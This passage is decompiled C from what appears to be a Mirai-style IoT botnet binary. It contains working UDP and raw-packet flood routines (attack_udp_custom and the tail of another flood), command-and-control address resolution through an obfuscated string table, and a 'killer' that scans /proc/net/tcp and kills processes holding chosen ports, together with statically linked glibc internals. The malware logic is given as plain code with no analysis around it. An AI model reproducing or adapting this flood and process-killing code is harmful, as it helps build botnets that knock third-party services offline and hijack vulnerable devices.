          uVar27 = (undefined4)((ulonglong)uVar28 >> 0x20);
          uVar25 = (undefined4)uVar28;
          if (cVar4 != '\0') {
            uVar25 = rand_str((int)__buf + 0x28,iVar18,uVar27,uVar27);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14,uVar25,uVar25);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar14;
          uVar14 = checksum_tcpudp(__buf,(int)__buf + 0x14,
                                   CONCAT11((char)(iVar18 + 0x14),(char)((uint)(iVar18 + 0x14) >> 8)
                                           ),iVar18 + 0x14);
          *(undefined2 *)((int)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)(local_20[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar18 + 0x28,0x4000,__addr,0x10);
          iVar26 = extraout_EDX_00;
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_custom @ 0804d09f ----
void attack_udp_custom(uint param_1,sockaddr *param_2,undefined1 param_3,undefined4 param_4)

{
  char cVar1;
  byte bVar2;
  short sVar3;
  short sVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  undefined2 uVar8;
  void *pvVar9;
  void *pvVar10;
  char *__s;
  uint uVar11;
  size_t sVar12;
  void *pvVar13;
  int __fd;
  uint uVar14;
  int iVar15;
  undefined2 uVar16;
  sockaddr *psVar17;
  char *__buf;
  uint local_58;
  sockaddr local_2c;
  undefined4 uStack_14;
  
  bVar2 = 0;
  uStack_14 = 0x804d0a8;
  pvVar9 = calloc(param_1 & 0xff,4);
  pvVar10 = calloc(param_1 & 0xff,4);
  sVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar4 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar6 = attack_get_opt_int(param_3,param_4,0x1b,1);
  uVar7 = attack_get_opt_int(param_3,param_4,0x1c,1);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  psVar17 = &local_2c;
  for (iVar15 = 4; iVar15 != 0; iVar15 = iVar15 + -1) {
    psVar17->sa_family = 0;
    psVar17->sa_data[0] = '\0';
    psVar17->sa_data[1] = '\0';
    psVar17 = (sockaddr *)((int)psVar17 + ((uint)bVar2 * -2 + 1) * 4);
  }
  __s = (char *)attack_get_opt_str(param_3,param_4,0x1d,0);
  bVar2 = attack_get_opt_int(param_3,param_4,0x1e,0);
  uVar8._1_1_ = (char)sVar4;
  uVar8._0_1_ = (char)((ushort)sVar4 >> 8);
  if (sVar4 == -1) {
    uVar11 = rand_next();
    sVar4 = (short)((ulonglong)uVar11 % 0xfbff) + 0x400;
    uVar8._1_1_ = (char)sVar4;
    uVar8._0_1_ = (char)((ushort)sVar4 >> 8);
  }
  if (__s == (char *)0x0) {
    if ((uVar6 != 1) || (uVar7 != 1)) {
      uVar11 = rand_next();
      uVar5 = (short)(uVar11 % ((uint)uVar7 - (uint)uVar6)) + uVar6;
    }
  }
  else {
    sVar12 = strlen(__s);
    uVar5 = (ushort)sVar12;
  }
  local_58 = (uint)uVar5;
  for (iVar15 = 0; iVar15 < (int)(param_1 & 0xff); iVar15 = iVar15 + 1) {
    pvVar13 = calloc(0xffff,1);
    *(void **)((int)pvVar9 + iVar15 * 4) = pvVar13;
    uVar16 = CONCAT11((char)sVar3,(char)((ushort)sVar3 >> 8));
    if (sVar3 == -1) {
      uVar11 = rand_next();
      sVar4 = (short)((ulonglong)uVar11 % 0xd8ef) + 10000;
      uVar16 = CONCAT11((char)sVar4,(char)((ushort)sVar4 >> 8));
    }
    *(undefined2 *)param_2->sa_data = uVar16;
    __fd = socket(2,2,0x11);
    *(int *)((int)pvVar10 + iVar15 * 4) = __fd;
    if (__fd == -1) {
      return;
    }
    local_2c.sa_family = 2;
    local_2c.sa_data[2] = '\0';
    local_2c.sa_data[3] = '\0';
    local_2c.sa_data[4] = '\0';
    local_2c.sa_data[5] = '\0';
    local_2c.sa_data._0_2_ = uVar8;
    bind(__fd,&local_2c,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar11._0_2_ = param_2[1].sa_family;
      uVar11._2_1_ = param_2[1].sa_data[0];
      uVar11._3_1_ = param_2[1].sa_data[1];
      uVar14 = rand_next();
      uVar11 = (uVar14 >> (param_2[1].sa_data[2] & 0x1fU)) +
               (uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 | uVar11 << 0x18)
      ;
      *(uint *)(param_2->sa_data + 2) =
           uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 | uVar11 * 0x1000000;
    }
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  do {
    for (uVar11 = 0; (param_1 & 0xff) != uVar11; uVar11 = uVar11 + 1) {
      if (__s == (char *)0x0) {
        __buf = *(char **)((int)pvVar9 + uVar11 * 4);
        if (cVar1 != '\0') {
          rand_str(__buf,local_58,pvVar9,pvVar9);
        }
        uVar14 = local_58;
        if (bVar2 == 0) goto LAB_0804d39c;
        for (iVar15 = 0; iVar15 < (int)(uint)bVar2; iVar15 = iVar15 + 1) {
          send(*(int *)((int)pvVar10 + uVar11 * 4),__buf,local_58,0x4000);
        }
      }
      else {
        uVar14 = strlen(__s);
        local_58 = uVar14 & 0xffff;
        __buf = __s;
        if (bVar2 == 0) {
LAB_0804d39c:
          send(*(int *)((int)pvVar10 + uVar11 * 4),__buf,uVar14 & 0xffff,0x4000);
        }
        else {
          for (iVar15 = 0; iVar15 < (int)(uint)bVar2; iVar15 = iVar15 + 1) {
            send(*(int *)((int)pvVar10 + uVar11 * 4),__s,uVar14 & 0xffff,0x4000);
          }
        }
      }
    }
  } while( true );
}

// ---- huawei_kill @ 0804d3df ----
void huawei_kill(void)

{
  kill(huawei_scanner_pid,9);
  return;
}

// ---- teardown_connection @ 0804d42c ----
void teardown_connection(void)

{
  if (fd_serv != -1) {
    close(fd_serv);
  }
  fd_serv = 0xffffffff;
  sleep(1);
  return;
}

// ---- resolve_cnc_addr @ 0804d46b ----
void resolve_cnc_addr(void)

{
  char *__cp;
  int iVar1;
  byte *pbVar2;
  uint uVar3;
  in_addr local_10;
  
  local_10.s_addr = 0x804d473;
  table_unlock_val(1);
  __cp = (char *)table_retrieve_val(1,0);
  iVar1 = inet_aton(__cp,&local_10);
  if (iVar1 == 0) {
    pbVar2 = (byte *)resolv_lookup(__cp);
    table_lock_val(1);
    if (pbVar2 != (byte *)0x0) {
      iVar1 = *(int *)(pbVar2 + 4);
      uVar3 = rand_next();
      DAT_080f93a8 = *(in_addr_t *)(iVar1 + (uVar3 % (uint)*pbVar2) * 4);
      resolv_entries_free(pbVar2);
      srv_addr._2_2_ = 0x2be2;
    }
  }
  else {
    DAT_080f93a8 = local_10.s_addr;
    srv_addr._2_2_ = 0x2be2;
    table_lock_val(1);
  }
  return;
}

// ---- nvr_scanner_kill @ 0804d921 ----
void nvr_scanner_kill(void)

{
  kill(nvr_scanner_pid,9);
  return;
}

// ---- killer_kill_by_port @ 0804e0f8 ----
int killer_kill_by_port(undefined2 param_1)

{
  byte bVar1;
  char cVar2;
  bool bVar3;
  bool bVar4;
  undefined2 uVar5;
  int iVar6;
  undefined4 uVar7;
  char *pcVar8;
  DIR *__dirp;
  dirent *pdVar9;
  ssize_t sVar10;
  DIR *__dirp_00;
  __pid_t __pid;
  int iVar11;
  undefined4 extraout_ECX;
  byte *unaff_EBP;
  undefined2 *puVar12;
  undefined2 *puVar13;
  byte *pbVar14;
  undefined4 *puVar15;
  undefined4 local_223d [4];
  undefined2 local_222d;
  undefined2 local_222b;
  undefined1 local_2229;
  byte local_221d;
  undefined2 uStack_221c;
  char local_201c [4096];
  char local_101c [4104];
  undefined4 uStack_14;
  
  uStack_14 = 0x804e10a;
  pcVar8 = local_201c;
  for (iVar11 = 0x400; iVar11 != 0; iVar11 = iVar11 + -1) {
    pcVar8[0] = '\0';
    pcVar8[1] = '\0';
    pcVar8[2] = '\0';
    pcVar8[3] = '\0';
    pcVar8 = pcVar8 + 4;
  }
  pcVar8 = local_101c;
  for (iVar11 = 0x400; iVar11 != 0; iVar11 = iVar11 + -1) {
    pcVar8[0] = '\0';
    pcVar8[1] = '\0';
    pcVar8[2] = '\0';
    pcVar8[3] = '\0';
    pcVar8 = pcVar8 + 4;
  }
  pbVar14 = &local_221d;
  for (iVar11 = 0x201; iVar11 != 0; iVar11 = iVar11 + -1) {
    *pbVar14 = 0;
    pbVar14 = pbVar14 + 1;
  }
  puVar15 = local_223d;
  for (iVar11 = 4; iVar11 != 0; iVar11 = iVar11 + -1) {
    *puVar15 = 0;
    puVar15 = puVar15 + 1;
  }
  puVar12 = &local_222d;
  util_itoa(CONCAT11((char)param_1,(char)((ushort)param_1 >> 8)),0x10,puVar12,0);
  iVar11 = util_strlen(puVar12);
  uVar5 = local_222d;
  if (iVar11 == 2) {
    local_2229 = 0;
    local_222d = 0x3030;
    local_222b = uVar5;
  }
  table_unlock_val(0xc);
  table_unlock_val(0xd);
  table_unlock_val(0xe);
  iVar11 = open("/proc/net/tcp",0);
  if (iVar11 == -1) {
    return 0;
  }
LAB_0804e1c4:
  do {
    do {
      iVar6 = util_fdgets(&local_221d,0x200,iVar11,unaff_EBP);
      if (iVar6 == 0) {
LAB_0804e2c9:
        close(iVar11);
        iVar11 = util_strlen(local_223d);
        if (iVar11 == 0) {
          table_lock_val(0xc);
          table_lock_val(0xd);
          table_lock_val(0xe);
          return 0;
        }
        iVar11 = 0;
        pcVar8 = (char *)table_retrieve_val(0xc,0,puVar12,puVar12);
        __dirp = opendir(pcVar8);
        if (__dirp != (DIR *)0x0) {
          while ((pdVar9 = readdir(__dirp), pdVar9 != (dirent *)0x0 && (iVar11 == 0))) {
            cVar2 = pdVar9->d_name[0];
            if ((byte)(cVar2 - 0x30U) < 10) {
              pcVar8 = pdVar9->d_name;
              uVar7 = table_retrieve_val(0xc,0,cVar2,cVar2);
              util_strcpy(local_201c,uVar7);
              iVar6 = util_strlen(local_201c);
              util_strcpy(local_201c + iVar6,pcVar8);
              uVar7 = table_retrieve_val(0xd,0);
              iVar6 = util_strlen(local_201c);
              util_strcpy(local_201c + iVar6,uVar7);
              sVar10 = readlink(local_201c,local_101c,0x1000);
              if (sVar10 != -1) {
                uVar7 = table_retrieve_val(0xc,0,extraout_ECX,extraout_ECX);
                util_strcpy(local_201c,uVar7);
                iVar6 = util_strlen(local_201c);
                util_strcpy(local_201c + iVar6,pcVar8);
                uVar7 = table_retrieve_val(0xe,0);
                iVar6 = util_strlen(local_201c);
                util_strcpy(local_201c + iVar6,uVar7);
                __dirp_00 = opendir(local_201c);
                if (__dirp_00 != (DIR *)0x0) {
                  while( true ) {
                    pdVar9 = readdir(__dirp_00);
                    if ((pdVar9 == (dirent *)0x0) || (iVar11 != 0)) break;
                    util_zero(local_101c,0x1000,local_201c,local_201c);
                    uVar7 = table_retrieve_val(0xc,0);
                    util_strcpy(local_201c,uVar7);
                    iVar6 = util_strlen(local_201c);
                    util_strcpy(local_201c + iVar6,pcVar8);
                    uVar7 = table_retrieve_val(0xe,0);
                    iVar6 = util_strlen(local_201c);
                    util_strcpy(local_201c + iVar6,uVar7);
                    iVar6 = util_strlen(local_201c);
                    util_strcpy(local_201c + iVar6,&DAT_080bd0ba);
                    iVar6 = util_strlen(local_201c);
                    util_strcpy(local_201c + iVar6,pdVar9->d_name);
                    sVar10 = readlink(local_201c,local_101c,0x1000);
                    if (sVar10 != -1) {
                      uVar7 = util_strlen(local_101c);
                      iVar6 = util_stristr(local_101c,uVar7,local_223d);
                      iVar6 = iVar6 + 1;
                      if (iVar6 != 0) {
                        iVar11 = 1;
                        __pid = util_atoi(pcVar8,10,iVar6,iVar6);
                        kill(__pid,9);
                      }
                    }
                  }
                  closedir(__dirp_00);
                }
              }
            }
          }
          closedir(__dirp);
        }
        sleep(1);
        table_lock_val(0xc);
        table_lock_val(0xd);
        table_lock_val(0xe);
        return iVar11;
      }
      iVar6 = 0;
      while( true ) {
        bVar1 = (&local_221d)[iVar6];
        unaff_EBP = &local_221d;
        if (bVar1 == 0) goto LAB_0804e1c4;
        if (bVar1 == 0x3a) break;
        iVar6 = iVar6 + 1;
      }
      puVar12 = (undefined2 *)(iVar6 + 2);
      do {
        puVar13 = puVar12;
        puVar12 = (undefined2 *)((int)puVar13 + 1);
      } while (((&local_221d)[(int)puVar13] & 0xdf) != 0);
      (&local_221d)[(int)puVar13] = 0;
      unaff_EBP = &local_221d + iVar6 + 2;
      uVar7 = util_strlen(unaff_EBP);
      iVar6 = util_stristr(unaff_EBP,uVar7,&local_222d);
    } while (iVar6 == -1);
    bVar4 = false;
    bVar3 = false;
    unaff_EBP = (byte *)0x0;
    while( true ) {
      bVar1 = (&local_221d)[(int)puVar12 + 1];
      puVar12 = (undefined2 *)((int)puVar12 + 1);
      puVar13 = puVar12;
      if (bVar1 == 0) break;
      if ((bVar1 == 0x20) || (bVar1 == 9)) {
        bVar3 = true;
      }
      else if (bVar3) {
        unaff_EBP = unaff_EBP + 1;
        if (unaff_EBP == (byte *)0x1) {
          if (*(char *)((int)&uStack_221c + (int)puVar12) == 'A') {
            bVar4 = true;
          }
        }
        else if (unaff_EBP == (byte *)0x7) {
          if (bVar4) {
            for (; ((&local_221d)[(int)puVar13] & 0xdf) != 0;
                puVar13 = (undefined2 *)((int)puVar13 + 1)) {
            }
            goto LAB_0804e299;
          }
          goto LAB_0804e1c4;
        }
        bVar3 = false;
      }
    }
    if (bVar4) {
LAB_0804e299:
      (&local_221d)[(int)puVar13] = 0;
      puVar12 = (undefined2 *)((int)puVar12 + (int)&local_221d);
      iVar6 = util_strlen(puVar12);
      if (iVar6 < 0x10) {
        util_strcpy(local_223d,puVar12,iVar6,iVar6);
        goto LAB_0804e2c9;
      }
    }
  } while( true );
}

// ---- kill @ 08051700 ----
int kill(__pid_t __pid,int __sig)

{
  uint uVar1;
  int in_GS_OFFSET;
  
  uVar1 = (**(code **)(in_GS_OFFSET + 0x10))();
  if (uVar1 < 0xfffff001) {
    return uVar1;
  }
  *(uint *)(in_GS_OFFSET + -8) = -uVar1;
  return -1;
}

// ---- __abort_fork_reset_child @ 080517d0 ----
void __abort_fork_reset_child(void)

{
  pthread_rwlock_init((pthread_rwlock_t *)lock,(pthread_rwlockattr_t *)0x0);
  return;
}

// ---- __isoc23_strtol @ 080525e0 ----
void __isoc23_strtol(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int in_GS_OFFSET;
  
  ____strtol_l_internal(param_1,param_2,param_3,0,1,*(undefined4 *)(in_GS_OFFSET + -0x28));
  return;
}

// ---- __isoc23_strtol_l @ 08052c70 ----

void __isoc23_strtol_l(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  ____strtol_l_internal(param_1,param_2,param_3,0,1,param_4);
  return;
}

// ---- __pthread_kill_implementation.constprop.0 @ 08053ac0 ----

int __pthread_kill_implementation_constprop_0(void)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  int in_GS_OFFSET;
  
  iVar4 = __x86_get_pc_thunk_di();
  iVar3 = *(int *)(in_GS_OFFSET + 0x14);
  if (iVar4 == *(int *)(in_GS_OFFSET + 8)) {
    (**(code **)(in_GS_OFFSET + 0x10))();
    getpid();
    uVar5 = (**(code **)(in_GS_OFFSET + 0x10))();
    iVar4 = 0;
    if (0xfffff000 < uVar5) {
      iVar4 = -uVar5;
    }
    goto LAB_08053b66;
  }
  (**(code **)(in_GS_OFFSET + 0x10))();
  piVar1 = (int *)(iVar4 + 0x484);
  LOCK();
  iVar2 = *piVar1;
  if (iVar2 == 0) {
    *piVar1 = 1;
  }
  UNLOCK();
  if (iVar2 != 0) {
    __lll_lock_wait_private(piVar1);
  }
  if (*(char *)(iVar4 + 0x481) == '\0') {
    getpid();
    uVar5 = (**(code **)(in_GS_OFFSET + 0x10))();
    if (uVar5 < 0xfffff001) goto LAB_08053b3b;
    iVar4 = -uVar5;
  }
  else {
LAB_08053b3b:
    iVar4 = 0;
  }
  LOCK();
  iVar2 = *piVar1;
  *piVar1 = 0;
  UNLOCK();
  if (1 < iVar2) {
    __lll_lock_wake_private(piVar1);
  }
  (**(code **)(in_GS_OFFSET + 0x10))();
LAB_08053b66:
  if (iVar3 != *(int *)(in_GS_OFFSET + 0x14)) {
    __stack_chk_fail();
  }
  return iVar4;
}

// ---- __pthread_kill_internal @ 08053c80 ----

void __pthread_kill_internal(void)

{
  __pthread_kill_implementation_constprop_0();
  return;
}

// ---- pthread_kill @ 08053c90 ----

int pthread_kill(pthread_t __threadid,int __signo)

{
  int iVar1;
  
  if (1 < __signo - 0x20U) {
    iVar1 = __pthread_kill_implementation_constprop_0();
    return iVar1;
  }
  return 0x16;
}

// ---- _int_free_maybe_consolidate.part.0 @ 08056240 ----
void __regparm3 _int_free_maybe_consolidate_part_0(undefined4 *param_1)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  void *pvVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int *piVar8;
  undefined4 *puVar9;
  undefined4 *__addr;
  int in_GS_OFFSET;
  uint local_44;
  undefined4 *local_3c;
  int *local_38;
  char local_21;
  int local_20;
  
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  if (param_1[2] == 0) {
    if (param_1 == &main_arena) goto LAB_08056439;
LAB_08056280:
    uVar6 = DAT_080f5184;
    local_38 = (int *)param_1[0xe];
    if (DAT_080f5198 == 0) {
      puVar9 = (undefined4 *)((uint)local_38 & 0xfff00000);
      local_3c = (undefined4 *)*puVar9;
      if (param_1 != local_3c) goto LAB_080566d7;
      local_44 = 0x100000;
    }
    else {
      local_44 = DAT_080f5198 * 4;
      puVar9 = (undefined4 *)(DAT_080f5198 * -4 & (uint)local_38);
      local_3c = (undefined4 *)*puVar9;
      if (param_1 != local_3c) {
LAB_080566d7:
        __libc_assert_fail("heap->ar_ptr == av","malloc.c",0x12f3,"_int_free_maybe_consolidate");
      }
    }
    if (local_38 == puVar9 + 6) {
      iVar7 = DAT_080f5184 + 0x10;
      piVar8 = local_38;
      __addr = puVar9;
      do {
        puVar9 = (undefined4 *)__addr[1];
        iVar2 = puVar9[2] + -8;
        uVar1 = (int)puVar9 + iVar2 & 0xf;
        local_38 = (int *)((iVar2 - uVar1) + (int)puVar9);
        if (local_38[1] != 1) {
          __libc_assert_fail("chunksize_nomask (p) == (0 | PREV_INUSE)","arena.c",0x229,"heap_trim")
          ;
        }
        local_38 = (int *)((int)local_38 - *local_38);
        iVar2 = uVar1 + (local_38[1] & 0xfffffff8U);
        uVar1 = iVar2 + 8;
        if (0x1e < iVar2 + 7U) {
          __libc_assert_fail("new_size > 0 && new_size < (long) (2 * MINSIZE)","arena.c",0x22c,
                             "heap_trim");
        }
        if ((local_38[1] & 1U) == 0) {
          uVar1 = uVar1 + *local_38;
        }
        if (((int)uVar1 < 1) || (local_44 <= uVar1)) {
          __libc_assert_fail("new_size > 0 && new_size < max_size","arena.c",0x22f,"heap_trim");
        }
        if ((local_44 - puVar9[2]) + uVar1 < (uint)(iVar7 + __addr[4])) {
          uVar1 = piVar8[1];
          puVar9 = __addr;
          local_38 = piVar8;
          break;
        }
        local_3c[0x115] = local_3c[0x115] - __addr[2];
        if (aligned_heap_area == local_44 + (int)__addr) {
          aligned_heap_area = 0;
        }
        munmap(__addr,local_44);
        if ((*(byte *)(local_38 + 1) & 1) == 0) {
          local_38 = (int *)((int)local_38 - *local_38);
          unlink_chunk_isra_0();
        }
        if (((int)local_38 + uVar1 & puVar9[4] - 1) != 0) {
          __libc_assert_fail("((unsigned long) ((char *) p + new_size) & (heap->pagesize - 1)) == 0"
                             ,"arena.c",0x23e,"heap_trim");
        }
        if ((int)local_38 + uVar1 != puVar9[2] + (int)puVar9) {
          __libc_assert_fail("((char *) p + new_size) == ((char *) heap + heap->size)","arena.c",
                             0x240,"heap_trim");
        }
        uVar1 = uVar1 | 1;
        local_3c[0xe] = local_38;
        local_38[1] = uVar1;
        piVar8 = local_38;
        __addr = puVar9;
      } while (local_38 == puVar9 + 6);
    }
    else {
      uVar1 = local_38[1];
    }
    uVar1 = uVar1 & 0xfffffff8;
    if ((((mp_ <= uVar1) && (uVar3 = uVar1 - 0x11, -1 < (int)uVar3)) && (uVar6 < uVar3)) &&
       ((uVar6 = -puVar9[4] & uVar3 - uVar6, uVar6 != 0 && (iVar7 = puVar9[2] - uVar6, 0x17 < iVar7)
        ))) {
      if ((int)may_shrink_heap_12 < 0) {
        local_44 = __libc_enable_secure;
        may_shrink_heap_12 = __libc_enable_secure;
        if (__libc_enable_secure == 0) {
          iVar2 = __open_nocancel("/proc/sys/vm/overcommit_memory",0x80000);
          if (-1 < iVar2) {
            iVar5 = __read_nocancel(iVar2,&local_21,1);
            if (0 < iVar5) {
              local_44 = (uint)(local_21 == '2');
            }
            may_shrink_heap_12 = local_44;
            __close_nocancel(iVar2);
          }
          if (may_shrink_heap_12 == 0) goto LAB_080564be;
        }
LAB_08056585:
        pvVar4 = mmap((void *)((int)puVar9 + iVar7),uVar6,0,0x32,-1,0);
        if (pvVar4 == (void *)0xffffffff) goto LAB_08056455;
        puVar9[3] = iVar7;
      }
      else {
        if (may_shrink_heap_12 != 0) goto LAB_08056585;
LAB_080564be:
        madvise((void *)((int)puVar9 + iVar7),uVar6,4);
      }
      puVar9[2] = iVar7;
      local_3c[0x115] = local_3c[0x115] - uVar6;
      local_38[1] = uVar1 - uVar6 | 1;
    }
  }
  else {
    malloc_consolidate();
    if (param_1 != &main_arena) goto LAB_08056280;
LAB_08056439:
    if (mp_ <= (*(uint *)(DAT_080f5218 + 4) & 0xfffffff8)) {
      if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
        systrim_constprop_0();
        return;
      }
      goto LAB_080566fa;
    }
  }
LAB_08056455:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
LAB_080566fa:
  __stack_chk_fail();
}

// ---- __malloc_fork_lock_parent @ 08058b80 ----
int __regparm3 __malloc_fork_lock_parent(int param_1)

{
  int *piVar1;
  bool bVar2;
  
  if (__malloc_initialized != '\0') {
    LOCK();
    bVar2 = list_lock == 0;
    if (bVar2) {
      list_lock = 1;
    }
    UNLOCK();
    if (!bVar2) {
      __lll_lock_wait_private(&list_lock);
    }
    piVar1 = &main_arena;
    do {
      LOCK();
      param_1 = *piVar1;
      bVar2 = param_1 == 0;
      if (bVar2) {
        *piVar1 = 1;
        param_1 = 0;
      }
      UNLOCK();
      if (!bVar2) {
        param_1 = __lll_lock_wait_private(piVar1);
      }
      piVar1 = (int *)piVar1[0x112];
    } while (piVar1 != &main_arena);
  }
  return param_1;
}

// ---- __malloc_fork_unlock_parent @ 08058c20 ----
void __malloc_fork_unlock_parent(void)

{
  int iVar1;
  int *piVar2;
  
  if (__malloc_initialized != '\0') {
    piVar2 = &main_arena;
    do {
      LOCK();
      iVar1 = *piVar2;
      *piVar2 = 0;
      UNLOCK();
      if (1 < iVar1) {
        __lll_lock_wake_private(piVar2);
      }
      iVar1 = list_lock;
      piVar2 = (int *)piVar2[0x112];
    } while (piVar2 != &main_arena);
    LOCK();
    list_lock = 0;
    UNLOCK();
    if (1 < iVar1) {
      __lll_lock_wake_private(&list_lock);
    }
  }
  return;
}

// ---- __malloc_fork_unlock_child @ 08058cc0 ----
void __malloc_fork_unlock_child(void)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  int in_GS_OFFSET;
  
  if (__malloc_initialized != '\0') {
    free_list_lock = 0;
    puVar1 = *(undefined4 **)(in_GS_OFFSET + -0xc);
    if (puVar1 != (undefined4 *)0x0) {
      puVar1[0x114] = 1;
    }
    free_list = (undefined4 *)0x0;
    puVar3 = &main_arena;
    do {
      *puVar3 = 0;
      if (puVar1 != puVar3) {
        puVar3[0x114] = 0;
        puVar2 = puVar3;
        puVar3[0x113] = free_list;
        free_list = puVar2;
      }
      puVar3 = (undefined4 *)puVar3[0x112];
    } while (puVar3 != &main_arena);
    list_lock = 0;
    return;
  }
  return;
}

// ---- fork @ 08062840 ----
__pid_t fork(void)

{
  int iVar1;
  undefined4 **ppuVar2;
  int *piVar3;
  int iVar4;
  int iVar5;
  uint *puVar6;
  uint uVar7;
  undefined4 **ppuVar8;
  undefined4 **ppuVar9;
  undefined4 *puVar10;
  undefined4 uVar11;
  undefined4 **ppuVar12;
  int in_GS_OFFSET;
  bool bVar13;
  byte bVar14;
  undefined8 uVar15;
  
  bVar14 = 0;
  iVar1 = *(int *)(in_GS_OFFSET + 0x14);
  iVar4 = *(int *)(in_GS_OFFSET + 0xc);
  bVar13 = iVar4 != 0;
  uVar15 = __run_prefork_handlers(bVar13);
  if (iVar4 == 0) {
    iVar4 = _Fork();
    if (iVar4 != 0) {
      uVar11 = *(undefined4 *)(in_GS_OFFSET + -8);
LAB_08062ba1:
      __run_postfork_handlers(2,bVar13,uVar15);
      if (iVar4 < 0) {
        *(undefined4 *)(in_GS_OFFSET + -8) = uVar11;
      }
      goto LAB_08062bbe;
    }
    __fork_generation = __fork_generation + 4;
  }
  else {
    _IO_proc_file_chain_lock();
    _IO_list_lock();
    __malloc_fork_lock_parent();
    iVar4 = _Fork();
    if (iVar4 != 0) {
      uVar11 = *(undefined4 *)(in_GS_OFFSET + -8);
      __malloc_fork_unlock_parent();
      _IO_list_unlock();
      _IO_proc_file_chain_unlock();
      goto LAB_08062ba1;
    }
    __fork_generation = __fork_generation + 4;
    __nptl_nthreads = 1;
    _dl_stack_cache_lock = 0;
    __default_pthread_attr_lock = 0;
    __getrandom_fork_subprocess();
    __abort_fork_reset_child();
    __malloc_fork_unlock_child();
    for (iVar4 = _IO_iter_begin(); iVar5 = _IO_iter_end(), iVar4 != iVar5;
        iVar4 = _IO_iter_next(iVar4)) {
      puVar6 = (uint *)_IO_iter_file(iVar4);
      if ((*puVar6 & 0x8000) == 0) {
        iVar5 = _IO_iter_file(iVar4);
        puVar10 = *(undefined4 **)(iVar5 + 0x48);
        *puVar10 = 0;
        puVar10[1] = 0;
        puVar10[2] = 0;
      }
    }
    _IO_list_resetlock();
    _IO_proc_file_chain_resetlock();
  }
  _dl_load_lock = 0;
  DAT_080f5674 = 0;
  DAT_080f5678 = 0;
  DAT_080f567c = 1;
  DAT_080f5680 = 0;
  DAT_080f5684 = 0;
  _dl_load_tls_lock = 0;
  DAT_080f5644 = 0;
  DAT_080f5648 = 0;
  DAT_080f564c = 1;
  DAT_080f5650 = 0;
  DAT_080f5654 = 0;
  ppuVar2 = *(undefined4 ***)(in_GS_OFFSET + 8);
  if (_dl_in_flight_stack != 0) {
    ppuVar12 = (undefined4 **)(_dl_in_flight_stack & 0xfffffffe);
    if ((_dl_in_flight_stack & 1) == 0) {
      puVar10 = *ppuVar12;
      piVar3 = ppuVar12[1];
      puVar10[1] = piVar3;
      *piVar3 = (int)puVar10;
    }
    else {
      ppuVar9 = &_dl_stack_used;
      ppuVar8 = (undefined4 **)_dl_stack_used[1];
      puVar10 = _dl_stack_used;
      if (ppuVar8 == &_dl_stack_used) {
        ppuVar9 = &_dl_stack_cache;
        ppuVar8 = (undefined4 **)_dl_stack_cache[1];
        puVar10 = _dl_stack_cache;
        if (ppuVar8 == &_dl_stack_cache) goto LAB_08062d0e;
      }
      if (ppuVar12 != ppuVar8) {
        __libc_assert_fail("l->next->prev == elem","../sysdeps/nptl/fork.h",0x55,"reclaim_stacks");
      }
      *ppuVar12 = puVar10;
      ppuVar12[1] = ppuVar9;
      *ppuVar9 = ppuVar12;
    }
LAB_08062d0e:
    _dl_in_flight_stack = 0;
  }
  ppuVar12 = (undefined4 **)_dl_stack_used;
  if ((undefined4 **)_dl_stack_used == &_dl_stack_used) {
    ppuVar12 = (undefined4 **)_dl_stack_user;
    if ((undefined4 **)_dl_stack_user != &_dl_stack_user) goto LAB_080629c0;
  }
  else {
    do {
      if (ppuVar2 != ppuVar12 + -0x18) {
        ppuVar12[2] = (undefined4 *)0x0;
        _dl_stack_cache_actsize = _dl_stack_cache_actsize + (int)ppuVar12[0x81];
        if (*(char *)(ppuVar12 + 0x6a) != '\0') {
          ppuVar12[10] = (undefined4 *)0x0;
          ppuVar8 = ppuVar12 + 0x4b;
          ppuVar12[0x49] = (undefined4 *)0x0;
          puVar10 = (undefined4 *)((uint)(ppuVar12 + 0xb) & 0xfffffffc);
          for (uVar7 = (uint)((int)ppuVar12 + (0x128 - (int)((uint)(ppuVar12 + 0xb) & 0xfffffffc)))
                       >> 2; uVar7 != 0; uVar7 = uVar7 - 1) {
            *puVar10 = 0;
            puVar10 = puVar10 + (uint)bVar14 * -2 + 1;
          }
          *(undefined1 *)(ppuVar12 + 0x6a) = 0;
          do {
            puVar10 = *ppuVar8;
            if (puVar10 != (undefined4 *)0x0) {
              *puVar10 = 0;
              puVar10[0x3f] = 0;
              uVar7 = (uint)((int)puVar10 + (0x100 - (int)((uint)(puVar10 + 1) & 0xfffffffc))) >> 2;
              puVar10 = (undefined4 *)((uint)(puVar10 + 1) & 0xfffffffc);
              for (; uVar7 != 0; uVar7 = uVar7 - 1) {
                *puVar10 = 0;
                puVar10 = puVar10 + (uint)bVar14 * -2 + 1;
              }
              *(undefined1 *)(ppuVar12 + 0x6a) = 1;
            }
            ppuVar8 = ppuVar8 + 1;
          } while (ppuVar8 != ppuVar12 + 0x6a);
        }
        __getrandom_reset_state(ppuVar12 + -0x18);
      }
